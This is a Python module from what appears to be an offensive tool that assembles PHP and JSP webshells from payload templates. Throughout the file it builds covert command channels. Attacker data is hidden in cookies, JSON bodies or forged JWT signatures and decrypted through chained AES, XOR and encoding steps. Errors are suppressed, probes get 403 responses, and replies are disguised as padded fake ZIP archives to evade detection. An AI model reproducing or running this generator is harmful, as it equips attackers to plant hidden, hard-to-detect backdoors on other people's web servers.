"""WebShell generation from the template files in ``resources/templates``.

PHP and JSP shells are assembled from three sources:

* a payload template (every non-encryption ``.php`` / ``.jsp`` file in the
  template directory) operating on the request data and producing the
  response data;
* a request/response harness for the selected communication mode;
* traffic encryption snippets (``AES-CBC.*`` / ``AES-256-GCM.*`` / ``xor.*``
  / ``base64.*``) referenced by the configured encryption chain.
"""

from __future__ import annotations

from collections.abc import Callable
from pathlib import Path

from clients.crypto import CryptoStep, validate_chain
from domain.configs import (
    COMMUNICATION_MODES,
    EncryptionStep,
    GeneratorConfig,
)

TEMPLATE_DIR = (
    Path(__file__).resolve().parents[1] / "resources" / "templates"
)

ENCRYPTION_FILES = {
    "AES-CBC": "AES-CBC.php",
    "AES-256-GCM": "AES-256-GCM.php",
    "XOR": "xor.php",
    "Base64": "base64.php",
    "Base64URL": "base64url.php",
    "Base36": "base36.php",
    "Hex": "hex.php",
}
JSP_ENCRYPTION_FILES = {
    "AES-CBC": "AES-CBC.jsp",
    "AES-256-GCM": "AES-256-GCM.jsp",
    "XOR": "xor.jsp",
    "Base64": "base64.jsp",
    "Base64URL": "base64url.jsp",
    "Base36": "base36.jsp",
    "Hex": "hex.jsp",
}
ENCRYPTION_FILES_BY_LANGUAGE = {
    "PHP": ENCRYPTION_FILES,
    "JSP": JSP_ENCRYPTION_FILES,
}
LANGUAGES = ("PHP", "JSP")
RESPONSE_ENCRYPTIONS = ("none", "gzip")


class GeneratorError(Exception):
    """Raised when the generation configuration cannot produce a shell."""


def _strip_php_tags(text: str) -> str:
    text = text.lstrip("\ufeff \t\r\n")
    if text.startswith("<?php"):
        text = text[5:]
    elif text.startswith("<?="):
        text = text[3:]
    if text.rstrip().endswith("?>"):
        text = text.rstrip()[:-2]
    return text.strip()


def _read_template(filename: str, language: str = "PHP") -> str:
    path = TEMPLATE_DIR / filename
    try:
        text = path.read_text(encoding="utf-8")
    except OSError as exc:
        raise GeneratorError(f"无法读取模板 {filename}：{exc}") from exc
    code = _strip_php_tags(text) if language == "PHP" else text.strip()
    if not code:
        raise GeneratorError(f"模板内容为空：{filename}")
    return code


def _encryption_files(language: str) -> dict[str, str]:
    try:
        return ENCRYPTION_FILES_BY_LANGUAGE[language]
    except KeyError as exc:
        raise GeneratorError(f"不支持的脚本语言：{language}") from exc


def _encryption_filenames(language: str) -> set[str]:
    return {
        filename.lower()
        for filename in _encryption_files(language).values()
    }


def _payload_template_paths(language: str) -> list[Path]:
    """Return payload files, excluding the encryption helper snippets."""
    extension = _template_extension(language)
    if not TEMPLATE_DIR.is_dir():
        return []
    excluded = _encryption_filenames(language)
    paths = [
        path
        for path in TEMPLATE_DIR.iterdir()
        if path.is_file()
        and path.suffix.lower() == extension
        and path.name.lower() not in excluded
    ]
    return sorted(paths, key=lambda path: path.name.casefold())


def payload_template_names(language: str = "PHP") -> list[str]:
    """List payload template names from the template directory."""
    return [path.stem for path in _payload_template_paths(language)]


def payload_template_path(name: str, language: str = "PHP") -> Path:
    for path in _payload_template_paths(language):
        if path.stem == name:
            return path
    raise GeneratorError(f"未找到 Payload 模板：{name}")


def payload_template_code(name: str, language: str = "PHP") -> str:
    """Return the executable payload snippet for a template file."""
    path = payload_template_path(name, language)
    return _read_template(path.name, language)


_RESERVED_FILENAMES = {
    "CON",
    "PRN",
    "AUX",
    "NUL",
    *(f"COM{i}" for i in range(1, 10)),
    *(f"LPT{i}" for i in range(1, 10)),
}


def _normalize_template_name(name: str) -> str:
    normalized = name.strip()
    if normalized.lower().endswith(".php"):
        normalized = normalized[:-4].strip()
    elif normalized.lower().endswith(".jsp"):
        normalized = normalized[:-4].strip()
    if not normalized:
        raise GeneratorError("模板名称不能为空")
    if any(char in '<>:"/\\|?*' for char in normalized):
        raise GeneratorError('模板名称不能包含 < > : " / \\ | ? *')
    if normalized.upper() in _RESERVED_FILENAMES:
        raise GeneratorError("模板名称不可用")
    return normalized


def _template_extension(language: str) -> str:
    if language == "PHP":
        return ".php"
    if language == "JSP":
        return ".jsp"
    raise GeneratorError(f"不支持的脚本语言：{language}")


def _normalize_snippet(code: str, language: str) -> str:
    return _strip_php_tags(code) if language == "PHP" else code.strip()


def validate_custom_template_name(
    name: str, language: str = "PHP"
) -> str:
    """Validate a new template name and return its normalized form."""
    if language not in LANGUAGES:
        raise GeneratorError(f"不支持的脚本语言：{language}")
    normalized = _normalize_template_name(name)
    filename = f"{normalized}{_template_extension(language)}"
    if filename.lower() in _encryption_filenames(language):
        raise GeneratorError("模板名称与加密模板冲突")
    if (TEMPLATE_DIR / filename).exists():
        raise GeneratorError("同名模板文件已存在")
    return normalized


def _write_payload_template(path: Path, code: str, language: str) -> Path:
    """Normalize the snippet, then write the PHP or JSP template file."""
    body = _normalize_snippet(code, language)
    if not body:
        raise GeneratorError("Payload 代码为空")
    content = f"<?php\n{body}\n" if language == "PHP" else f"{body}\n"
    path.write_text(content, encoding="utf-8")
    return path


def save_custom_payload_template(
    name: str, code: str, language: str = "PHP"
) -> Path:
    """Persist a user-created payload template as a PHP or JSP file."""
    normalized = validate_custom_template_name(name, language)
    TEMPLATE_DIR.mkdir(parents=True, exist_ok=True)
    extension = _template_extension(language)
    return _write_payload_template(
        TEMPLATE_DIR / f"{normalized}{extension}", code, language
    )


def save_payload_template(
    name: str, code: str, language: str = "PHP"
) -> Path:
    """Save edits back to the selected payload template file."""
    return _write_payload_template(
        payload_template_path(name, language), code, language
    )


def _php_quote(value: str) -> str:
    escaped = value.replace("\\", "\\\\").replace("'", "\\'")
    return f"'{escaped}'"


def _java_quote(value: str) -> str:
    escaped = (
        value.replace("\\", "\\\\")
        .replace('"', '\\"')
        .replace("\r", "\\r")
        .replace("\n", "\\n")
        .replace("\t", "\\t")
    )
    return f'"{escaped}"'


def _validate_chain(config: GeneratorConfig) -> None:
    if not config.encrypt_request:
        return
    chain = [
        CryptoStep(step.algorithm, step.parameter)
        for step in config.encryption_chain
    ]
    try:
        validate_chain(chain, config.connection_password.strip())
    except ValueError as exc:
        raise GeneratorError(str(exc)) from exc


def validate_config(config: GeneratorConfig) -> None:
    if config.language not in LANGUAGES:
        raise GeneratorError(f"不支持的脚本语言：{config.language}")
    if config.communication.upper() not in COMMUNICATION_MODES:
        raise GeneratorError(f"不支持的通信方式：{config.communication}")
    if config.response_encryption not in RESPONSE_ENCRYPTIONS:
        raise GeneratorError(
            f"不支持的响应加密方式：{config.response_encryption}"
        )
    if not config.connection_password.strip():
        raise GeneratorError("连接密码不能为空")
    if not 100 <= config.response_code <= 599:
        raise GeneratorError("响应码必须在 100-599 之间")
    if config.payload_code is None:
        payload_template_code(config.payload_name, config.language)
    elif not config.payload_code.strip():
        raise GeneratorError("自定义 Payload 代码为空")
    _validate_chain(config)
    if (
        config.communication.upper() == "JWT"
        and config.encrypt_request
        and config.encryption_chain
        and config.encryption_chain[-1].algorithm == "XOR"
    ):
        raise GeneratorError(
            "JWT 通信方式的加密链最后一步不能是 XOR"
        )


def _prepare(config: GeneratorConfig) -> tuple[
    str, str, list[EncryptionStep], list[str], bool
]:
    """Load payload/snippets and resolve the effective encryption chain."""
    if config.language not in LANGUAGES:
        raise GeneratorError(f"不支持的脚本语言：{config.language}")
    communication = config.communication.upper()
    if communication not in COMMUNICATION_MODES:
        raise GeneratorError(f"不支持的通信方式：{config.communication}")
    if not 100 <= config.response_code <= 599:
        raise GeneratorError("响应码必须在 100-599 之间")

    if config.payload_code is not None:
        payload = (
            _strip_php_tags(config.payload_code)
            if config.language == "PHP"
            else config.payload_code.strip()
        )
        if not payload:
            raise GeneratorError("自定义 Payload 代码为空")
    else:
        payload = payload_template_code(
            config.payload_name, config.language
        )

    password = config.connection_password.strip()
    chain: list[EncryptionStep] = []
    for step in config.encryption_chain:
        parameter = step.parameter.strip()
        if step.algorithm in ("AES-CBC", "AES-256-GCM") and not parameter:
            parameter = password
        chain.append(EncryptionStep(step.algorithm, parameter))
    encrypt_request = config.encrypt_request and bool(chain)

    snippets: list[str] = []
    if encrypt_request:
        seen: set[str] = set()
        mapping = _encryption_files(config.language)
        for step in chain:
            filename = mapping.get(step.algorithm)
            if filename is None:
                raise GeneratorError(f"不支持的加密算法：{step.algorithm}")
            if step.algorithm not in seen:
                snippets.append(_read_template(filename, config.language))
                seen.add(step.algorithm)

    return (
        communication,
        payload,
        chain,
        snippets,
        encrypt_request,
    )


def _php_request_block(communication: str, password: str) -> list[str]:
    key = _php_quote(password)
    if communication == "GET":
        return [f"$ws_data = (string)($_GET[{key}] ?? '');"]
    if communication == "POST":
        return [f"$ws_data = (string)($_POST[{key}] ?? '');"]
    if communication == "JWT":
        return [
            "$authorization = $_SERVER['HTTP_AUTHORIZATION'] ?? '';",
            "if ($authorization === '') {",
            "    $authorization = "
            "$_SERVER['REDIRECT_HTTP_AUTHORIZATION'] ?? '';",
            "}",
            "if ($authorization === '' && function_exists('getallheaders')) {",
            "    $headers = array_change_key_case(",
            "        getallheaders(), CASE_LOWER",
            "    );",
            "    $authorization = $headers['authorization'] ?? '';",
            "}",
            "$token = preg_replace('/^Bearer\\s+/i', '', $authorization);",
            "$parts = explode('.', $token);",
            "$signature = $parts[2] ?? '';",
            "$header = base64_decode(",
            "    strtr(substr($signature, 0, 6), '-_', '+/') . '==', true",
            ");",
            "$length = $header !== false && strlen($header) >= 4",
            "    ? unpack('n', $header, 2)[1]",
            "    : 0;",
            "$ws_data = $length > 0",
            "    ? substr($signature, 6, $length)",
            "    : '';",
        ]
    if communication == "COOKIE":
        return [f"$ws_data = (string)($_COOKIE[{key}] ?? '');"]
    if communication == "RAW":
        return ["$ws_data = file_get_contents('php://input');"]
    return [
        "$body = json_decode(file_get_contents('php://input'), true);",
        f"$ws_data = isset($body[{key}]) ? (string)$body[{key}] : '';",
    ]


def _decrypt_expr(
    step: EncryptionStep, inner: str, quote: Callable[[str], str]
) -> str:
    """Build the decryption call for one chain step in the target language."""
    parameter = quote(step.parameter.strip())
    if step.algorithm == "AES-CBC":
        return f"aesCbcDecrypt({inner}, {parameter})"
    if step.algorithm == "AES-256-GCM":
        return f"aesGcmDecrypt({inner}, {parameter})"
    if step.algorithm == "XOR":
        return f"xorTransform({inner}, {parameter})"
    if step.algorithm == "Base64URL":
        return f"base64UrlDecode({inner})"
    if step.algorithm == "Base36":
        return f"base36Decode({inner})"
    if step.algorithm == "Hex":
        return f"hexDecode({inner})"
    return f"base64Decode({inner}, {parameter})"


def _jsp_request_block(communication: str, password: str) -> list[str]:
    key = _java_quote(password)
    if communication in ("GET", "POST"):
        return [
            f"String wsData = request.getParameter({key});",
            'if (wsData == null) { wsData = ""; }',
        ]
    if communication == "JWT":
        return [
            'String authorization = request.getHeader("Authorization");',
            'String wsData = "";',
            "if (authorization != null) {",
            '    if (authorization.regionMatches(true, 0, "Bearer ", 0, 7)) {',
            "        authorization = authorization.substring(7);",
            "    }",
            '    String[] parts = authorization.trim().split("[.]");',
            "    if (parts.length > 2 && parts[2].length() > 6) {",
            "        byte[] header = Base64.getUrlDecoder().decode(",
            '            parts[2].substring(0, 6) + "=="',
            "        );",
            "        int length = "
            "((header[2] & 0xff) << 8) | (header[3] & 0xff);",
            "        if (length > 0 && 6 + length <= parts[2].length()) {",
            "            wsData = parts[2].substring(6, 6 + length);",
            "        }",
            "    }",
            "}",
        ]
    if communication == "COOKIE":
        marker = _java_quote(password)
        return [
            'String wsData = "";',
            'String wsCookieHeader = request.getHeader("Cookie");',
            "if (wsCookieHeader != null) {",
            '    String[] wsCookieParts = wsCookieHeader.split(";");',
            "    for (String wsCookiePart : wsCookieParts) {",
            "        int wsEquals = wsCookiePart.indexOf('=');",
            "        if (wsEquals >= 0 && wsCookiePart.substring(0, wsEquals).trim()"
            f".equals({marker})) {{",
            "            wsData = wsCookiePart.substring(wsEquals + 1).trim();",
            "            break;",
            "        }",
            "    }",
            "}",
            "try { wsData = java.net.URLDecoder.decode("
            'wsData.replace("+", "%2B"), "ISO-8859-1"); '
            "} catch (Exception ignored) { }",
        ]
    read_lines = [
        "InputStream wsInput = request.getInputStream();",
        "ByteArrayOutputStream wsBuffer = new ByteArrayOutputStream();",
        "byte[] wsChunk = new byte[4096];",
        "int wsLength;",
        "while ((wsLength = wsInput.read(wsChunk)) != -1) {",
        "    wsBuffer.write(wsChunk, 0, wsLength);",
        "}",
    ]
    if communication == "RAW":
        return read_lines + [
            'String wsData = new String(wsBuffer.toByteArray(), "ISO-8859-1");'
        ]
    marker = _java_quote(f'"{password}"')
    return read_lines + [
        'String wsBody = new String(wsBuffer.toByteArray(), "ISO-8859-1");',
        "String wsData = \"\";",
        f"String wsMarker = {marker};",
        "int wsKeyIndex = wsBody.indexOf(wsMarker);",
        "if (wsKeyIndex >= 0) {",
        "    int wsColon = wsBody.indexOf(':', wsKeyIndex + wsMarker.length());",
        "    int wsStart = wsColon >= 0 ? wsBody.indexOf('\"', wsColon + 1) : -1;",
        "    int wsEnd = wsStart >= 0 ? wsBody.indexOf('\"', wsStart + 1) : -1;",
        "    if (wsStart >= 0 && wsEnd >= 0) {",
        "        wsData = wsBody.substring(wsStart + 1, wsEnd);",
        "    }",
        "}",
    ]


_RESPONSE_HEADER = "PK\\x03\\x04\\x14\\x00\\x06"
_RESPONSE_CONTENT_TYPE = "application/zip"
_RESPONSE_TAIL = b"PK\x05\x06" + b"\x00" * 18
_RESPONSE_OFFSET = 137
_RESPONSE_SUFFIX_MIN = 16
_RESPONSE_PAD_MIN = 2048
_RESPONSE_PAD_MAX = 8192


def _php_response_encryption_lines() -> list[str]:
    """Compress with raw DEFLATE at a fixed offset, then add random padding."""
    return [
        "if ($ws_response === 'ok') {",
        "    $ws_origin = '';",
        "} else {",
        "    $ws_inner = gzdeflate($ws_response);",
        "    $ws_padding = max(",
        f"        {_RESPONSE_SUFFIX_MIN},",
        f"        random_int({_RESPONSE_PAD_MIN}, {_RESPONSE_PAD_MAX})"
        f" - {_RESPONSE_OFFSET} - strlen($ws_inner)",
        "    );",
        f'    $ws_origin = "{_RESPONSE_HEADER}"',
        "        . gzencode(",
        f"            random_bytes({_RESPONSE_OFFSET})",
        "            . $ws_inner",
        "            . random_bytes($ws_padding)",
        "        )",
        '        . "PK\\x05\\x06"',
        '        . str_repeat("\\0", 18);',
        "}",
        "echo $ws_origin;",
    ]


def _jsp_response_encryption_helpers() -> list[str]:
    return [
        "private byte[] gzipEncode(byte[] data) {",
        "    try {",
        "        ByteArrayOutputStream buffer = new ByteArrayOutputStream();",
        "        GZIPOutputStream stream = new GZIPOutputStream(buffer);",
        "        stream.write(data);",
        "        stream.close();",
        "        return buffer.toByteArray();",
        "    } catch (Exception error) {",
        "        return new byte[0];",
        "    }",
        "}",
        "",
        "private byte[] deflateRaw(byte[] data) {",
        "    try {",
        "        ByteArrayOutputStream buffer = new ByteArrayOutputStream();",
        "        Deflater deflater = new Deflater(",
        "            Deflater.DEFAULT_COMPRESSION, true",
        "        );",
        "        DeflaterOutputStream stream = new DeflaterOutputStream(",
        "            buffer, deflater",
        "        );",
        "        stream.write(data);",
        "        stream.close();",
        "        deflater.end();",
        "        return buffer.toByteArray();",
        "    } catch (Exception error) {",
        "        return new byte[0];",
        "    }",
        "}",
        "",
        "private byte[] padResponse(byte[] data) {",
        "    try {",
        "        SecureRandom random = new SecureRandom();",
        "        byte[] inner = deflateRaw(data);",
        f"        int suffix = Math.max({_RESPONSE_SUFFIX_MIN}, "
        f"{_RESPONSE_PAD_MIN} + random.nextInt("
        f"{_RESPONSE_PAD_MAX - _RESPONSE_PAD_MIN + 1})"
        f" - {_RESPONSE_OFFSET} - inner.length);",
        "        ByteArrayOutputStream output = new ByteArrayOutputStream();",
        f"        byte[] prefix = new byte[{_RESPONSE_OFFSET}];",
        "        byte[] padding = new byte[suffix];",
        "        random.nextBytes(prefix);",
        "        random.nextBytes(padding);",
        "        output.write(prefix);",
        "        output.write(inner);",
        "        output.write(padding);",
        "        return output.toByteArray();",
        "    } catch (Exception error) {",
        "        return new byte[0];",
        "    }",
        "}",
    ]


def _jsp_response_encryption_lines() -> list[str]:
    """Gzip the padded response between fake ZIP header and tail."""
    tail_bytes = ", ".join(str(byte) for byte in _RESPONSE_TAIL)
    return [
        'byte[] origin = wsResponse.getBytes("ISO-8859-1");',
        'if (!wsResponse.equals("ok")) {',
        "    OutputStream output = response.getOutputStream();",
        "    output.write(new byte[]{80, 75, 3, 4, 20, 0, 6});",
        "    output.write(gzipEncode(padResponse(origin)));",
        f"    output.write(new byte[]{{{tail_bytes}}});",
        "}",
    ]


def _assemble_php(
    config: GeneratorConfig,
    communication: str,
    payload: str,
    chain: list[EncryptionStep],
    snippets: list[str],
    encrypt_request: bool,
) -> str:
    password = config.connection_password.strip()
    lines: list[str] = [
        "<?php",
        "error_reporting(0);",
        f"http_response_code({config.response_code});",
    ]
    if config.response_encryption == "gzip":
        lines.append(
            f"header('Content-Type: {_RESPONSE_CONTENT_TYPE}');"
        )
    if config.use_session:
        lines.append(
            "session_start();$_SESSION['ws']=1;session_write_close();"
        )
    if config.keep_alive:
        lines.append(
            "ignore_user_abort(true);set_time_limit(0);"
            "header('Connection: keep-alive');"
        )
    lines.extend(snippets)
    lines.extend(_php_request_block(communication, password))
    lines.append("$ws_response = '';")
    if encrypt_request:
        for step in reversed(chain):
            lines.append(
                f"$ws_data = {_decrypt_expr(step, '$ws_data', _php_quote)};"
            )
    lines.extend(
        (
            "if ($ws_data === '') {",
            "    http_response_code(403);",
            "    exit;",
            "}",
        )
    )
    lines.append(payload)
    if config.response_encryption == "gzip":
        lines.extend(_php_response_encryption_lines())
    else:
        lines.append("echo $ws_response;")
    return "\n".join(lines).rstrip() + "\n"


def _assemble_jsp(
    config: GeneratorConfig,
    communication: str,
    payload: str,
    chain: list[EncryptionStep],
    snippets: list[str],
    encrypt_request: bool,
) -> str:
    password = config.connection_password.strip()
    session_value = "true" if config.use_session else "false"
    imports = [
        "java.io.*",
        "java.util.*",
        *(["java.util.zip.*"] if config.response_encryption == "gzip" else []),
        "java.security.*",
        "javax.crypto.*",
        "javax.crypto.spec.*",
        "java.util.Base64",
        "javax.script.*",
    ]
    content_type = (
        _RESPONSE_CONTENT_TYPE
        if config.response_encryption == "gzip"
        else "text/plain; charset=ISO-8859-1"
    )
    lines: list[str] = [
        f'<%@ page contentType="{content_type}" session="{session_value}"'
        ' trimDirectiveWhitespaces="true" %>',
        f'<%@ page import="{",".join(imports)}" %>',
    ]
    helpers = list(snippets)
    if config.response_encryption == "gzip":
        helpers.extend(_jsp_response_encryption_helpers())
    if helpers:
        lines.append("<%!")
        lines.extend(helpers)
        lines.append("%>")
    lines.append("<%")
    lines.append(f"response.setStatus({config.response_code});")
    if config.use_session:
        lines.append('session.setAttribute("ws", "1");')
    if config.keep_alive:
        lines.append('response.setHeader("Connection", "keep-alive");')
    lines.extend(_jsp_request_block(communication, password))
    lines.append('String wsResponse = "";')
    if encrypt_request:
        for step in reversed(chain):
            lines.append(
                f"wsData = {_decrypt_expr(step, 'wsData', _java_quote)};"
            )
    lines.extend(
        (
            "if (wsData == null || wsData.isEmpty()) {",
            "    response.setStatus(403);",
            "    return;",
            "}",
        )
    )
    lines.append(payload)
    if config.response_encryption == "gzip":
        lines.extend(_jsp_response_encryption_lines())
    else:
        lines.append("out.print(wsResponse);")
    lines.append("%>")
    return "\n".join(lines).rstrip() + "\n"


def generate(config: GeneratorConfig, validate: bool = True) -> str:
    """Compose the complete PHP or JSP WebShell source."""
    if validate:
        validate_config(config)
    communication, payload, chain, snippets, encrypt_request = _prepare(config)
    if config.language == "JSP":
        return _assemble_jsp(
            config,
            communication,
            payload,
            chain,
            snippets,
            encrypt_request,
        )
    return _assemble_php(
        config,
        communication,
        payload,
        chain,
        snippets,
        encrypt_request,
    )
